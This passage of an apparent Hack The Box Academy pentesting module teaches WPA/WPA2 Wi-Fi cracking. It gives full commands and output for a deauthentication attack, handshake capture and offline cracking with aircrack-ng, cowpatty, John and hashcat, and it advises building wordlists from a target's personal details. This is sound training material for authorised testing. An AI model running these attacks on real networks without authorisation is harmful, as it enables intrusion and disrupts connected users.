<!-- htb-academy-module: 312 -->

# Introduction

---

Wi-Fi is an essential part of modern life, connecting our devices to the internet at home, at work, and in public spaces. While it's designed with security in mind, weak passwords and misconfigurations often leave networks open to attack. Wi-Fi password cracking involves testing these weaknesses to recover the passphrase or encryption key protecting the network.

When assessing the security of a wireless network, one of the first things we look at is the strength of the password or pre-shared key (PSK). The reason for this straightforward: strong passwords can dramatically increase the time and effort required for an attacker to break in. Whether we're working with a captured handshake or a hashed key, the success of our cracking attempts largely depends on the quality of our wordlist and the techniques we apply.

There are countless ways to build wordlists and approach password cracking, each with its own strengths depending on the context. Since most passwords are chosen by people, they often follow familiar patterns, reflect personal habits, or stick to factory defaults. Being able to stop these tendencies and shape a strategy around them can make all the difference for us as pentesters.

---


## Wi-Fi Encryption Standards

Wireless networks typically use one of these security protocols:

| <b>Protocol</b>	|	 <b>Status</b>	|	 <b>Security Level</b> |
| ----------- | ----------- | ----------- |
| `802.11 (Legacy)` | Deprecated	 | Very Weak	 |
| `802.11b (WEP)`			|		Deprecated |	Very Weak |
| `802.11g/n (WPA)`	 |	Deprecated |	Weak |
| `802.11n/ac (WPA2)`	| Widely used	| Strong (if passphrase is strong) |
| `802.11ac/ax (WPA3)`		|	Current	|	Strongest (so far) |
| `Open Networks`	| Active	| No Security	 |
| `OWE (Opportunistic Wireless Encryption)` | Emerging | Better than open, but lacks authentication |
| `WPA2-Enterprise` | Active | High (with certificate validation) |
| `WPA3-Enterprise` | Active | Very High |

---

In this module, we'll dive into both traditional and advanced techniques for cracking WPA2 networks, many of which also apply to other wireless security protocols covered in separate Wi-Fi modules. We'll explore methods like generating wordlists from default credentials or user-specific patterns, using mask-based and rule-based cracking, as well as combination and hybrid attacks. We'll also break down the differences between CPU and GPU-based cracking, highlighting the strengths and trade-offs of each.

---


## The Traditional WPA Password Attack

A traditional WPA password attack involves four key steps: Reconnaissance, Handshake Capture, Password Cracking, and Access Verification. 

1. `Reconnaissance`: Identify nearby Wi-Fi networks (airodump-ng).
2. `Handshake Capture`: Listen for or trigger a handshake by disconnecting a connected client (aireplay-ng).
3. `Password Cracking`: Use a wordlist or brute-force to attempt to crack the handshake (aircrack-ng, hashcat, cowpatty, john).
4. `Access Verification`: If cracked successfully, test the key by connecting to the network.

In the next section, we'll take a hands-on approach and explore a variety of tools commonly used to crack WPA/WPA2 passwords.


# The Traditional WPA Password Attack

---

In this section, we will walk through the process of capturing the 4-Way Handshake, which is essential for attacking WPA/WPA2-PSK networks. We'll start by verifying that the handshake capture is complete and usable. After that, we'll demonstrate how to recover the Pre-Shared Key (PSK) by cracking the handshake, giving you a clear understanding of how WPA/WPA2-PSK networks can be compromised. Finally, we'll connect to the network using the recovered key to show its practical use.

Keep in mind that the PMKID attack can sometimes bypass the need for a deauthentication step entirely. Still, the typical WPA/WPA2 workflow usually includes the following stages

1. `Reconnaissance`
2. `Handshake Capture`
3. `Password Cracking`
4. `Access Verification`


In some scenarios, we may choose not to perform cracking at all. Instead, we could use a hostile portal or evil twin attack to trick users into revealing their credentials directly. While this method can yield faster results, it is noisier and substantially more intrusive than capturing a PMKID or handshake and cracking it offline.

---

## 1. Reconnaissance

We begin by enabling monitor mode on our wlan0 interface using airmon-ng.

```shell
sudo airmon-ng start wlan0

Found 2 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    559 NetworkManager
    798 wpa_supplicant

PHY     Interface       Driver          Chipset

phy0    wlan0           rt2800usb       Ralink Technology, Corp. RT2870/RT3070
                (mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
                (mac80211 station mode vif disabled for [phy0]wlan0)
```

Once our interface is in monitor mode, we can use airodump-ng to scan for available Wi-Fi networks and their associated clients. Additionally, we can use the option `-w WPA` to save the output of the scan into a file.


```shell
airodump-ng wlan0mon -c 1 -w WPA

21:58:02  Created capture file "WPA-01.cap".

 CH  1 ][ Elapsed: 48 s ][ 2024-08-29 21:58 ]

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 80:2D:BF:FE:13:83  -47 100      471       10    0   1   54   WPA2 CCMP   PSK  HackTheBox                                                    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 80:2D:BF:FE:13:83  8A:00:A9:9B:ED:1A  -29    1 - 5      0      656  EAPOL  HackTheBox
```

---

## 2. Handshake Capture

The second step is to capture the 4-way handshake. This handshake occurs when a client connects to a WPA/WPA2-protected Wi-Fi network. By capturing this exchange, we obtain the necessary data to attempt password cracking offline.

![4-Way Handshake diagram: Client and Access Point exchange messages. Steps: Probe Request-Response, Authentication, Association; Message 1: Annonce; Message 2: Snonce + MIC; Message 3: Sends GTK + MIC; Message 4: Acknowledges Key installation. Pre-shared key: 256 bits.](images/module-312-001.png)

By executing a deauthentication attack on connected clients using `aireplay-ng`, it forces them to reconnect to the access point. This allows us to capture the 4-way handshake using airodump-ng.

```shell
aireplay-ng -0 5 -a 80:2D:BF:FE:13:83 -c 8A:00:A9:9B:ED:1A wlan0mon

21:58:33  Waiting for beacon frame (BSSID: 80:2D:BF:FE:13:83) on channel 1
21:58:33  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
21:58:33  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
21:58:34  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
21:58:35  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
21:58:35  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
```

After initiating the deauthentication attack, the WPA handshake should appear in the `airodump-ng` output within a few seconds, indicating a successful capture.

```shell
airodump-ng wlan0mon -c 1 -w WPA

21:58:02  Created capture file "WPA-01.cap".


 CH  1 ][ Elapsed: 48 s ][ 2024-08-29 21:58 ][ WPA handshake: 80:2D:BF:FE:13:83 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 80:2D:BF:FE:13:83  -47 100      471       10    0   1   54   WPA2 CCMP   PSK  HackTheBox                                                    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 80:2D:BF:FE:13:83  8A:00:A9:9B:ED:1A  -29    1 - 5      0      656  EAPOL  HackTheBox
```

---


## 3. Password Cracking

We can now proceed with cracking the captured handshake in order to retrieve the pre-shared key (PSK). Several tools are available for cracking WPA handshakes, including John the Ripper, Hashcat, Cowpatty, and Aircrack-ng, among others. Let's examine each of these tools individually.

---

#### Using Cowpatty

[CowPatty](https://github.com/joswr1ght/cowpatty) is a tool commonly used to verify and crack WPA handshakes. To validate whether a proper handshake has been captured, we can use CowPatty in check mode with the `-c` flag, followed by the capture file using `-r`.

```shell
cowpatty -c -r WPA-01.cap

cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

Collected all necessary data to mount crack against WPA2/PSK passphrase.

```

If a valid handshake is present, CowPatty will indicate so in the output. This confirms that the file can be used for cracking attempts. To crack a WPA-PSK handshake using CowPatty, we need to specify the capture file, the dictionary (wordlist) file, and the SSID of the target Wi-Fi network. The `-f` option specifies the wordlist, `-r` provides the path to the packet capture file, and `-s` defines the SSID:

```shell
cowpatty -r WPA-01.cap -f /opt/wordlist.txt -s HackTheBox

cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

Collected all necessary data to mount crack against WPA2/PSK passphrase.
Starting dictionary attack.  Please be patient.

The PSK is "<SNIP>".

18 passphrases tested in 0.06 seconds:  284.77 passphrases/second
```

---

#### Using Aircrack-ng

We can also use [aircrack-ng](https://www.aircrack-ng.org/doku.php?id=aircrack-ng) to crack the WPA-PSK from a captured handshake file. This tool tests each password in the provided wordlist against the handshake to try and recover the correct pre-shared key (PSK). We can use `-w` to specify the path to the wordlist.


```shell
aircrack-ng WPA-01.cap -w /opt/wordlist.txt  

Reading packets, please wait...
Opening -
Opening WPA-01.cap

   #  BSSID              ESSID                     Encryption

   1  80:2D:BF:FE:13:83  HackTheBox                WPA (1 handshake)

Choosing first network as target.

Reading packets, please wait...
Opening WPA-01.cap
Opening -
1 potential targets



                               Aircrack-ng 1.6 

      [00:00:00] 83/10303727 keys tested (626.74 k/s) 

      Time left: 4 hours, 34 minutes, 0 seconds                  0.00%

                          KEY FOUND! [ <SNIP> ]


      Master Key     : 2B CF 5F 47 88 34 B7 14 66 50 16 C2 CE 8B 43 A6 
                       88 BD 0B E4 71 D7 2B C6 3D AD 5A 3F 12 6B 4E D5 

      Transient Key  : 98 F0 56 93 98 3F 41 F8 93 04 C5 CA 57 62 AE 52 
                       D0 30 5A FE 7A 01 4C 15 4B 53 48 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 

      EAPOL HMAC     : 15 57 98 06 85 99 8A DB A2 5F 05 54 D7 AE 8C 44 
```

---

#### Using John the Ripper

[John the Ripper](https://github.com/openwall/john) can also be used to recover WPA passphrases. However, since John requires a specific hash format, we must first extract and convert the necessary data from the `.cap` or `.pcap` file using [wpapcap2john](https://github.com/willstruggle/john/blob/master/wpapcap2john). This tool parses the captured 4-Way Handshake and generates a hash that John can use for offline password cracking.

```shell
/opt/wpapcap2john wpa-Induction.pcap

File wpa-Induction.pcap: Radiotap headers stripped
Dumping M3/M2 at 5.655957 BSSID 00:0C:41:82:B2:55 ESSID 'Coherer' STA 00:0D:93:82:36:3A
Coherer:$WPAPSK$Coherer#..l/Uf7J..qHUXMunTE3nfbMWSwxv27Ua0XutIOrfRSuv9gOCIugIVGlosMyXdNxfBZUAYmgKqeb6GBPxLiIZr56NtWTGR/Cp5ldAk61.5I0.Ec.2...........nTE3nfbMWSwxv27Ua0XutIOrfRSuv9gOCIugIVGlosM.................................................................3X.I.E..1uk0.E..1uk2.E..1uk0....................................................................................................................................................................................../t.....U...8FWdk8OpPckhewBwt4MXYI:000d9382363a:000c4182b255:000c4182b255::WPA2:verified:wpa-Induction.pcap

2 ESSIDS processed and 1 AP/STA pairs processed
1 handshakes written
```

We can then use the extracted hash with John the Ripper and a wordlist to begin cracking:

```shell
cat hash 

Coherer:$WPAPSK$Coherer#..l/Uf7J..qHUXMunTE3nfbMWSwxv27Ua0XutIOrfRSuv9gOCIugIVGlosMyXdNxfBZUAYmgKqeb6GBPxLiIZr56NtWTGR/Cp5ldAk61.5I0.Ec.2...........nTE3nfbMWSwxv27Ua0XutIOrfRSuv9gOCIugIVGlosM.................................................................3X.I.E..1uk0.E..1uk2.E..1uk0....................................................................................................................................................................................../t.....U...8FWdk8OpPckhewBwt4MXYI:000d9382363a:000c4182b255:000c4182b255::WPA2:verified:wpa-Induction.pcap
```

```shell
john hash --wordlist=/usr/share/wordlists/rockyou.txt --format=wpapsk

Warning: detected hash type "wpapsk", but the string is also recognized as "wpapsk-pmk"
Use the "--format=wpapsk-pmk" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (wpapsk, WPA/WPA2/PMF/PMKID PSK [PBKDF2-SHA1 128/128 AVX 4x])
Cost 1 (key version [0:PMKID 1:WPA 2:WPA2 3:802.11w]) is 2 for all loaded hashes
Will run 4 OpenMP threads
Note: Minimum length forced to 2 by format
Press 'q' or Ctrl-C to abort, almost any other key for status
Warning: Only 11 candidates left, minimum 16 needed for performance.
Induction        (Coherer)
1g 0:00:00:00 DONE (2025-06-10 14:19) 100.0g/s 1100p/s 1100c/s 1100C/s asdf..asdasdfsaf
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

To display the cracked password after john has completed the cracking process, we can use the `--show` option.

```shell
john hash  --show

Coherer:Induction:000d9382363a:000c4182b255:000c4182b255::WPA2:verified:wpa-Induction.pcap
```


---

#### Using Hashcat

To crack WPA/WPA2 passwords with [Hashcat](https://hashcat.net/hashcat/), we first need to extract the appropriate hash from a `.pcap` or `.pcapng` capture file into Hashcat's accepted format. [hcxpcapngtool](https://github.com/ZerBea/hcxtools) is the go-to utility to convert handshake captures into Hashcat-friendly format.

```shell
hcxpcapngtool -o hash wpa-Induction.pcap

hcxpcapngtool 6.2.7 reading from wpa-Induction.pcap...

summary capture file
--------------------
file name................................: wpa-Induction.pcap
version (pcap/cap).......................: 2.4 (very basic format without any additional information)
timestamp minimum (GMT)..................: 04.01.2007 01:14:45
timestamp maximum (GMT)..................: 04.01.2007 01:15:26
used capture interfaces..................: 1
<SNIP>

session summary
---------------
processed cap files...................: 1
```

We can then inspect the hash to verify that it's the format we expect.

```shell
cat hash

WPA*01*592da88096c461da246c69001e877f3d*000c4182b255*000d9382363a*436f6865726572***
WPA*02*a462a7029ad5ba30b6af0df391988e45*000c4182b255*000d9382363a*436f6865726572*3e8e967dacd960324cac5b6aa721235bf57b949771c867989f49d04ed47c6933*0203007502010a00100000000000000000cdf405ceb9d889ef3dec42609828fae546b7add7baecbb1a394eac5214b1d386000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac020100000fac040100000fac020000*02
```
 
Finally, to crack the hash, we use the `-m 22000` option in Hashcat, followed by the hash file and the wordlist we want to use for the brute-force attack.

```shell
hashcat -m 22000 --force hash /opt/wordlist.txt

hashcat (v6.2.5) starting

You have enabled --force to bypass dangerous warnings and errors!
This can hide serious problems and should only be done when debugging.
Do not report hashcat issues encountered when using --force.

OpenCL API (OpenCL 2.0 pocl 1.8  Linux, None+Asserts, RELOC, LLVM 11.1.0, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
=====================================================================================================================================
* Device #1: pthread-AMD EPYC 7302P 16-Core Processor, 1433/2930 MB (512 MB allocatable), 2MCU

Minimum password length supported by kernel: 8
Maximum password length supported by kernel: 63

INFO: All hashes found in potfile! Use --show to display them.

Started: Thu Aug 29 21:35:09 2024
Stopped: Thu Aug 29 21:35:09 2024
```

Once Hashcat successfully cracks the PSK, we can rerun the same command with the `--show argument` to display the cracked password.

```shell
hashcat -m 22000 --force hash /opt/wordlist.txt --show

cf3b81c9764f573c0fe30d21b40540d1:d8d63deb29d5:a234e93dcc12:HTBWireless:<SNIP>
8d4a1324dffc596883d96a1296fcb0d1:d8d63deb29d5:a234e93dcc12:HTBWireless:<SNIP>
```

Hashcat is widely regarded as the `go-to` tool for password cracking among penetration testers. It supports a variety of advanced attack modes, including mask attacks, rule-based attacks, combination attacks, and the use of custom wordlists, making it highly versatile for different cracking scenarios. We'll explore these password cracking techniques in detail in the upcoming sections.


---

## 4. Access Verification

Once a valid PSK has been obtained (or valid credentials, in the case of WPA2-Enterprise), we can proceed with access verification. To do this, we simply enter the PSK or credentials into the system's network manager when prompted.

![Wi-Fi connection notification: "Connection Established. You are now connected to the Wi-Fi network 'HackTheBox'." Option to not show the message again.](images/module-312-002.png)

---


## Common Pitfalls

Cracking WPA or WPA2 handshakes can be highly time-consuming and in many cases unsuccessful. Whether the network type is WPA2 (offline cracking), WPA3 (online cracking), or WPA2-Enterprise (offline cracking), we may face several challenges during the process:

1. The actual password may not exist in our `wordlist`.
2. Brute-force attacks can take an impractical amount of time if we lack information about the `password structure`.
3. WPA/WPA2 passwords can range from `8` to `63` characters, depending on the implementation, making exhaustive searches difficult.
4. Passwords may be too `complex` or `unique` to appear in commonly used wordlists.
5. Default or commonly used password patterns may be `overlooked` during our attempts.

---

Regardless of the wireless standard we are targeting, it's important to ask ourselves a few key questions to improve our chances of success:

1. `Is the target network using WPA-Enterprise?` If so, we may be able to gather information about specific users, which can help us craft more effective, personalized wordlists.
2. `Do we know anything about the administrator?` Personal connections or online presence might reveal hobbies or interests that could influence password choices.
3. `Does the SSID indicate a default configuration?` If yes, we can attempt default password wordlists or create a custom list based on the device model or manufacturer.
4. `Do we have the computational resources to perform brute-force attacks?` If resources permit, we could consider incremental brute-force or hybrid attacks as a last resort.

Knowing the answer to these questions greatly benefit our cracking efforts. In the upcoming sections, we will explore techniques to analyze password patterns and apply strategies to improve cracking efficiency.


# Anatomy of a Password

---

When attempting to crack a password for a wireless network, it's important to consider how the password may have been constructed. From names of pets and loved ones to hobbies or personal interests, passwords are often based on memorable elements. After all, most people prefer not to memorize complex, secure passwords, and not everyone uses a password manager.

In this section, we will explore several common password trends at a high level to help guide our cracking efforts:

1. `Simple Passwords`
2. `Sequential and Keyboard Pattern Passwords`
3. `Birthdays, Anniversaries, and Pet Names`
4. `Substituting Letters and Numbers with Symbols`
5. `Common Phrases and Song Lyrics`
6. `Passwords Created to Meet Minimum Security Policies`

---

## 1. Simple Passwords

Depending on the user's native language, passwords are often constructed using a combination of words, numbers, and other simple elements. A common example is the use of basic phrases, such as `password123`.

If proper password policies are not enforced, users may continue to use weak, easily guessable passwords. Ultimately, users prioritize convenience, and unfortunately, this often leads to poor security practices. 

To crack these types of password effectively, we can consider the following strategies:

1. `Using large precompiled wordlists`: Wordlists like `rockyou.txt` or those available from sources such as [Crackstation](https://crackstation.net/) offer extensive collections of commonly used or weak passwords. In most cases, we won't know the exact password policy for a given target, which makes it practical to "start simple" with a traditional dictionary-based attack. Only after exhausting these baseline options should we escalate to more advanced techniques.
2. `Generating a targeted wordlist`: Tailoring a wordlist based on information relevant to the organization or individual (such as names, company references, or significant dates) can yield great results. 

---

## 2. Sequential and Keyboard Pattern Passwords

On the other hand, some users may opt for passwords that are sequential and easy to remember. While these may seem like a more secure option, they are, in fact, highly predictable. With the right mask attack, we can often retrieve these passwords with relative ease. Common examples include:

- `123456789` 
- `abcdefghijklmnopqrstuvwxyz`

Alternatively, they may follow patterns like:

- `iopiopiop123`

Sequential passwords generally adhere to predictable patterns, making them vulnerable to various attack methodologies. When targeting these types of passwords, consider the following techniques.

1. `Variable-length brute-forcing`: Trying different password lengths systematically can help crack these simple sequences.
2. `Mask-based brute-forcing`: Using a mask to focus on predictable patterns (e.g., a combination of numbers and letters) can reduce the cracking time.


We'll cover these in more detail in the upcoming sections.

---

## 3. Birthdays, Anniversaries, and Pets

Let's consider an example user, whom we'll call `Joe`. Joe may have a pet named `Cleo`, a birthday on `February 26th`, and a strong interest in `Hack The Box Academy`. Many users, like Joe, tend to create passwords based on personal details. After all, life events or tangible connections are often easier to remember than complex, secure passwords like `sjoipejfrAW123190i2u3`.

In Joe's case, he might select a password such as:

- `226cleo1234!`
- `Academy226`
- `Cleo2024`
- `Feb26HTB`
- `CleoHTB26`

Personal details such as birthdays, pet names, or hobbies can significantly impact the choice of passwords, making them vulnerable to targeted attacks. These patterns can be exploited with the right wordlist or information.

With these types of personal passwords, we can employ the following strategies:

1. `Generating personalized wordlist`: Creating a wordlist based on the individual's name, their pet's name, birthdate, and personal interests can improve our chances of success. In the upcoming sections, we will discuss several tools that can assist us with this.
2. `Running a Hybrid Mask Attack`: Hashcat's "Hybrid" attack mode simplifies the process of appending (or prepending) a mask to a wordlist. If our cracking efforts fail using the personalized wordlist alone, we might try using the same wordlist again as part of a hybrid attack.

---

## 4. Substituting Letters and Numbers with Symbols

In an attempt to make their password `more secure`, Joe might modify it by replacing some letters with numbers or symbols, such as `@`, `!`, or `4`. This is a common practice among users, as it can seem like an easy way to strengthen a password while still keeping it memorable. For instance, substituting an `A` for `4` is a simple change that many users adopt for their usernames or passwords.

If Joe were to update his password from `Secure` to something more complex, he might create variations like:

- `S3cur3!`
- `SeCur3!`

These types of passwords, while seemingly more secure, are still vulnerable to cracking. We can approach them algorithmically, by applying transformations based on common human password patterns. This can be performed with:

1. `Hashcat Rules`: By applying a suitable Hashat rule, we can streamline the transformation of a wordlist's letters, numbers, and symbols. In addition to the many useful rules available online, we can create a custom rule file ourselves, and we will explore this in an upcoming section.

---

## 5. Common Phrases and Song Lyrics

When testing an organization with multiple wireless access points, we might find that the password is something simple yet memorable, such as the organization's `motto`, `slogan`, or `jingle`. Similarly, for personal networks, many users may opt for easily recognizable phrases, like their favorite song lyrics or quotes.

These types of passwords are often predictable and can be cracked if we identify the phrase or song that inspired the password choice. For example, a company might use its well-known slogan as a password, or an individual might choose lyrics from a favorite song like:

- `ImagineAllThePeople!`
- `LetItBe123`

Even passphrases can be susceptible to attacks, especially if the phrase is popular or widey-known. Fortunately, publicly available tools can help generate wordlists based on themes like [song lyrics](https://github.com/dagonis/syngsong).

---

## 6. A Password to Fulfill the Bare Minimum Policy

Many users end up combining several of the common password trends when creating their passwords. As part of our reconnaissance phase, it's crucial to gather as much information as possible about the target users, administrators, and others. The more details we have, the better we can tailor our wordlists. After all, for personal networks, the password will likely be something personal to the administrator, and for enterprise networks, the user identity we capture will often follow a similar pattern.

However, in many cases and especially in enterprise environments, users tend to create passwords that only meet the bare minimum requirements set by a password policy. For instance, it is not uncommon to encounter passwords like `Password123!` during an engagement. These passwords may be simple, but can still provide access, so it's always worth trying them first. Here's how we can approach this:

1. `Using Pre-existing Wordlists`: We can begin by trying widely-used wordlists such as rockyou.txt or those available from sources like CrackStation. These lists often contain simple variations of commonly-used passwords that meet the minimum policy requirements.
2. `Combinator or Hybrid Mask Attacks`: If the password policy is known, we can employ a combinator or hybrid mask attack with a pre-established wordlist to generate password variations that fulfill the policy's character length and complexity requirements.

---

In the next sections, we'll explore these techniques in greater detail. We will also showcase advanced techniques for generating wordlists to further augment our password recovery capabilities.


# CPU vs GPU Based Cracking

---

Password cracking is a task that benefits tremendously from parallelism. When cracking WPA handshakes or PMKIDs, especially without prior knowledge of the password or when dictionary-based attacks fail, we turn to brute-force and mask attacks. These involve generating and testing a massive number of password candidates. In such scenarios, a high hash rate is critical. The more guesses we can make per second, the better our chances of recovering the password in a reasonable amount of time.

Whether recovering a WPA-PSK from a handshake or PMKID, or targeting identity-based hashes in WPA-Enterprise, a key consideration is choosing the right hardware for the cracking process. Tools like Hashcat give us the flexibility to choose between `CPU` or `GPU` based cracking, each with its own set of trade-offs. GPU-based cracking is generally preferred because it can perform a massive number of parallel computations, significantly accelerating the process—especially for hash types used in Wi-Fi security. While CPU-based cracking is typically slower, it can offer greater versatility for certain hash algorithms or when GPU support is unavailable.

#### CPU (Central Processing Unit)
- `Core Count`: Typically ranges from 2 to 16 cores in consumer-grade systems.
- `Design Purpose`: Optimized for sequential execution. Ideal for tasks that require handling instructions one at a time.
- `Parallelism`: While modern CPUs support some level of parallel processing via multithreading, they are not inherently designed for massive parallelization.
- `Use in Cracking`: CPU-based cracking is practical when GPU resources aren't available. It's fully capable of performing the task, but is significantly slower in comparison.
- `Best For`: Smaller hash sets, testing scripts, or environments with limited hardware access.

#### GPU (Graphics Processing Unit)
- `Core Count`: Typically equipped with hundreds to thousands of smaller cores built specifically for parallel workloads.
- `Design Purpose`: Built for high-throughput parallel processing, allowing simultaneous computation of many operations. Perfect for tasks like hash generation.
- `Use in Cracking`: Ideal for brute-force, dictionary, or mask-based attacks, where millions of hash computations per second are needed.
- `Best For`: Large-scale password cracking efforts where performance and speed are critical.


---


## Hash Rate & Volume: CPU vs. GPU

When comparing the performance of CPUs and GPUs in password cracking, it's important to shift our focus from just clock speeds or core counts to a more meaningful metric: `hash rate`. Hash rate refers to the number of hash computations a system can perform per second (essentially, how many password guesses can be attempted in a given time).

![Diagram comparing 16-Core GPU and 4-Core CPU.Top: 16-Core GPU splits tasks among cores 1-4, 5-8, 9-12, 13-16, each handling four passwords (Pass1 to Pass16).Bottom: 4-Core CPU assigns one password to each core (Password1 to Password4).](images/module-312-003.png)

#### Example Scenario

To illustrate the difference, let's imagine a simplified scenario: each core, whether on a CPU or GPU, can compute one hash per second. While this isn't realistic, it helps us understand the concept.

- `CPU with 4 cores` = 4 hashes/second → 4 password attempts/second
- `GPU with 16 cores` = 16 hashes/second → 16 password attempts/second

Even with identical core performance, the greater number of cores on the GPU allows it to achieve a much higher hash rate.

---

## Real-World Hardware Implications

In actual setups, a typical CPU might have `2` to `16` high-performance cores, whereas modern GPUs can feature anywhere from `1,500` to over `3,000` cores, depending on the model. These cores are optimized for parallel computation, enabling GPUs to compute tens of thousands of hashes per second, making them the go-to choice for large-scale password cracking.

In summary, the advantage of GPU-based cracking largely comes from volume. More cores equals more hashes, which equals faster password recovery.

---


## Identifying Available Devices with Hashcat

Before running any cracking session, it's helpful to identify what devices (CPU, GPU, etc.) are available on the system. We can do this using the `-I` argument with hashcat as shown below:


```shell
hashcat -I

hashcat (v6.1.1) starting...

CUDA Info:
==========

CUDA.Version.: 10.1

Backend Device ID #1 (Alias: #7)
  Name...........: GeForce GTX 1080
  Processor(s)...: 20
  Clock..........: 1733
  Memory.Total...: 8119 MB
  Memory.Free....: 8006 MB

Backend Device ID #2 (Alias: #8)
  Name...........: GeForce GTX TITAN X
  Processor(s)...: 24
  Clock..........: 1076
  Memory.Total...: 12212 MB
  Memory.Free....: 12104 MB

Backend Device ID #3 (Alias: #9)
  Name...........: GeForce GTX TITAN
  Processor(s)...: 14
  Clock..........: 954
  Memory.Total...: 6083 MB
  Memory.Free....: 6012 MB

OpenCL Info:
============

OpenCL Platform ID #1
  Vendor..: Advanced Micro Devices, Inc.
  Name....: AMD Accelerated Parallel Processing
  Version.: OpenCL 2.1 AMD-APP (2766.4)

  Backend Device ID #4
    Type...........: GPU
    Vendor.ID......: 1
    Vendor.........: Advanced Micro Devices, Inc.
    Name...........: gfx900
    Version........: OpenCL 2.0 AMD-APP (2766.4)
    Processor(s)...: 64
    Clock..........: 1107
    Memory.Total...: 8176 MB (limited to 4048 MB allocatable in one block)
    Memory.Free....: 8064 MB
    OpenCL.Version.: OpenCL C 2.0
    Driver.Version.: 2766.4 (PAL,HSAIL)

OpenCL Platform ID #2
  Vendor..: Intel(R) Corporation
  Name....: Intel(R) OpenCL
  Version.: OpenCL 1.2 LINUX

  Backend Device ID #5
    Type...........: CPU
    Vendor.ID......: 8
    Vendor.........: Intel(R) Corporation
    Name...........: Intel(R) Xeon(R) CPU E5-2670 0 @ 2.60GHz
    Version........: OpenCL 1.2 (Build 76921)
    Processor(s)...: 32
    Clock..........: 2600
    Memory.Total...: 129164 MB (limited to 32291 MB allocatable in one block)
    Memory.Free....: 129100 MB
    OpenCL.Version.: OpenCL C 1.2
    Driver.Version.: 1.2.0.76921

  Backend Device ID #6
    Type...........: Accelerator
    Vendor.ID......: 8
    Vendor.........: Intel(R) Corporation
    Name...........: Intel(R) Many Integrated Core Acceleration Card
    Version........: OpenCL 1.2 (Build 76921)
    Processor(s)...: 236
    Clock..........: 1052
    Memory.Total...: 5773 MB (limited to 1924 MB allocatable in one block)
    Memory.Free....: 5709 MB
    OpenCL.Version.: OpenCL C 1.2
    Driver.Version.: 1.2

OpenCL Platform ID #3
  Vendor..: NVIDIA Corporation
  Name....: NVIDIA CUDA
  Version.: OpenCL 1.2 CUDA 10.1.105

  Backend Device ID #7 (Alias: #1)
    Type...........: GPU
    Vendor.ID......: 32
    Vendor.........: NVIDIA Corporation
    Name...........: GeForce GTX 1080
    Version........: OpenCL 1.2 CUDA
    Processor(s)...: 20
    Clock..........: 1733
    Memory.Total...: 8119 MB (limited to 2029 MB allocatable in one block)
    Memory.Free....: 8000 MB
    OpenCL.Version.: OpenCL C 1.2
    Driver.Version.: 418.39

  Backend Device ID #8 (Alias: #2)
    Type...........: GPU
    Vendor.ID......: 32
    Vendor.........: NVIDIA Corporation
    Name...........: GeForce GTX TITAN X
    Version........: OpenCL 1.2 CUDA
    Processor(s)...: 24
    Clock..........: 1076
    Memory.Total...: 12212 MB (limited to 3053 MB allocatable in one block)
    Memory.Free....: 12096 MB
    OpenCL.Version.: OpenCL C 1.2
    Driver.Version.: 418.39

  Backend Device ID #9 (Alias: #3)
    Type...........: GPU
    Vendor.ID......: 32
    Vendor.........: NVIDIA Corporation
    Name...........: GeForce GTX TITAN
    Version........: OpenCL 1.2 CUDA
    Processor(s)...: 14
    Clock..........: 954
    Memory.Total...: 6083 MB (limited to 1520 MB allocatable in one block)
    Memory.Free....: 5952 MB
    OpenCL.Version.: OpenCL C 1.2
    Driver.Version.: 418.39
```

This will list all supported OpenCL-compatible devices on the system, along with device IDs, device Types (CPU, GPU, etc.), vendor and platform info, maximum threads, memory, and supported hash modes.

---

## Selecting Device Type and ID

Hashcat supports multiple [OpenCL](https://developer.nvidia.com/opencl) device types, allowing us to choose what kind of hardware to leverage for cracking:

1. `CPU`: Useful for hashes that require complex logic or when GPU resources are unavailable.
2. `GPU`: Ideal for high-speed cracking due to their ability to handle massive parallel computations.
3. `FPGA, DSP, or Co-Processor`: Specialized hardware accelerators that can be used in specific environments for enhanced performance.

To specify which OpenCL device to use in Hashcat, the `-D` flag is used to define the type of device:

- `-D 1` tells Hashcat to use the CPU
- `-D 2` tells Hashcat to use the GPU

In addition to this, the `-d` flag allows you to select specific device IDs within the chosen category:

- `-d 1` selects Backend Device ID #1
- `-d 5` selects Backend Device ID #5

This gives us control over which hardware resources are used during password cracking.

For example, if we want to utilize a GPU for cracking, we can use the `-D 2` flag in Hashcat to specify GPU usage. To target a specific GPU, such as `GeForce GTX TITAN X`, we can identify its backend device ID from the list provided by the `hashcat -I` command. If its device ID is 8, we would use `-d 8` to select it.

```shell
hashcat -m 22000 -D 2 -d 8 hash /opt/wordlist.txt 

hashcat (v6.2.5) starting

You have enabled --force to bypass dangerous warnings and errors!
This can hide serious problems and should only be done when debugging.
Do not report hashcat issues encountered when using --force.

OpenCL API (OpenCL 1.2 CUDA) - Platform #3 [The pocl project]
=============================================================
* Device #8: OpenCL 1.2 CUDA, NVIDIA Corporation
```


---

## Understanding and Defining Hashcat Workloads

